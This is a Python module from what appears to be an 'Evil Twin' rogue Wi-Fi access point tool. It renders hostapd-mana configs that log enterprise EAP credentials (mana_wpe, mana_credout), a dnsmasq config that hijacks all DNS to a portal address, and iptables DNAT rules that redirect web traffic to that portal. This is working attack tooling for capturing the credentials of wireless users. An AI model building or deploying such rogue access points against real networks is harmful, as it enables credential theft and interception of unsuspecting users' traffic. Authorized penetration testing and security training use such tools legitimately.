"""Pure config renderers for the external Evil Twin tools.

These functions only build text/argument lists; they never spawn processes.
That keeps config generation unit-testable without root or radio hardware.
"""

from __future__ import annotations

import re
from pathlib import Path

from ..config.models import EvilTwinConfig, WpaMode

_IW_TYPE_RE = r"type\s+(\S+)"


def netmask_from_prefix(prefix: int) -> str:
    """Return a dotted IPv4 netmask for a CIDR prefix length."""

    if not 0 <= prefix <= 32:
        raise ValueError(f"invalid IPv4 prefix length: {prefix}")
    mask = (0xFFFFFFFF << (32 - prefix)) & 0xFFFFFFFF
    return ".".join(str((mask >> shift) & 0xFF) for shift in (24, 16, 8, 0))


def render_hostapd(
    config: EvilTwinConfig,
    *,
    interface: str,
    ssid: str,
    channel: int,
    credout: Path | None = None,
) -> str:
    """Render a hostapd or hostapd-mana configuration file."""

    hostapd = config.hostapd
    lines: list[str] = [
        f"interface={interface}",
        "driver=nl80211",
        f"ssid={ssid}",
        f"hw_mode={hostapd.hw_mode}",
        f"channel={channel}",
        "auth_algs=1",
        "wmm_enabled=1",
        "ignore_broadcast_ssid=0",
        f"country_code={hostapd.country_code}",
    ]

    if hostapd.wpa_mode is WpaMode.ENTERPRISE:
        lines.extend(
            [
                "wpa=2",
                "wpa_key_mgmt=WPA-EAP",
                "wpa_pairwise=CCMP",
                "rsn_pairwise=CCMP",
                "ieee8021x=1",
                "eap_server=1",
                "eapol_version=1",
            ]
        )
        if hostapd.mana_wpe:
            lines.append("mana_wpe=1")
        if credout is not None:
            lines.append(f"mana_credout={credout}")
    else:
        passphrase = hostapd.wpa_passphrase
        lines.extend(
            [
                "wpa=2",
                "wpa_key_mgmt=WPA-PSK",
                f"wpa_passphrase={passphrase}",
                "rsn_pairwise=CCMP",
            ]
        )

    return "\n".join(lines) + "\n"


def render_dnsmasq(
    config: EvilTwinConfig,
    *,
    interface: str,
    portal_ip: str | None = None,
) -> str:
    """Render a dnsmasq config that hands out leases and hijacks DNS."""

    portal = config.portal
    address = portal_ip or portal.ip
    mask = netmask_from_prefix(portal.netmask)
    lines = [
        f"interface={interface}",
        "bind-interfaces",
        "except-interface=lo",
        "no-resolv",
        "no-hosts",
        f"dhcp-range={portal.dhcp_start},{portal.dhcp_end},{mask},{portal.lease_time}",
        f"dhcp-option=3,{address}",
        f"dhcp-option=6,{address}",
        f"address=/#/{address}",
        "dhcp-authoritative",
        "log-dhcp",
        "log-queries",
    ]
    return "\n".join(lines) + "\n"


def iptables_rule_args(
    action: str,
    *,
    ap_interface: str,
    portal_ip: str,
    portal_port: int,
    binary: str = "iptables",
) -> list[str]:
    """Return a full iptables command for ``action`` (``-C``/``-A``/``-D``)."""

    if action not in {"-C", "-A", "-D"}:
        raise ValueError(f"unsupported iptables action: {action}")
    return [
        binary,
        "-w",
        "-t",
        "nat",
        action,
        "PREROUTING",
        "-i",
        ap_interface,
        "-p",
        "tcp",
        "--dport",
        "80",
        "-j",
        "DNAT",
        "--to-destination",
        f"{portal_ip}:{portal_port}",
    ]


def interface_mode(iw_output: str) -> str | None:
    """Extract ``type <mode>`` from ``iw dev <if> info`` output."""

    match = re.search(_IW_TYPE_RE, iw_output)
    return match.group(1).strip().lower() if match else None
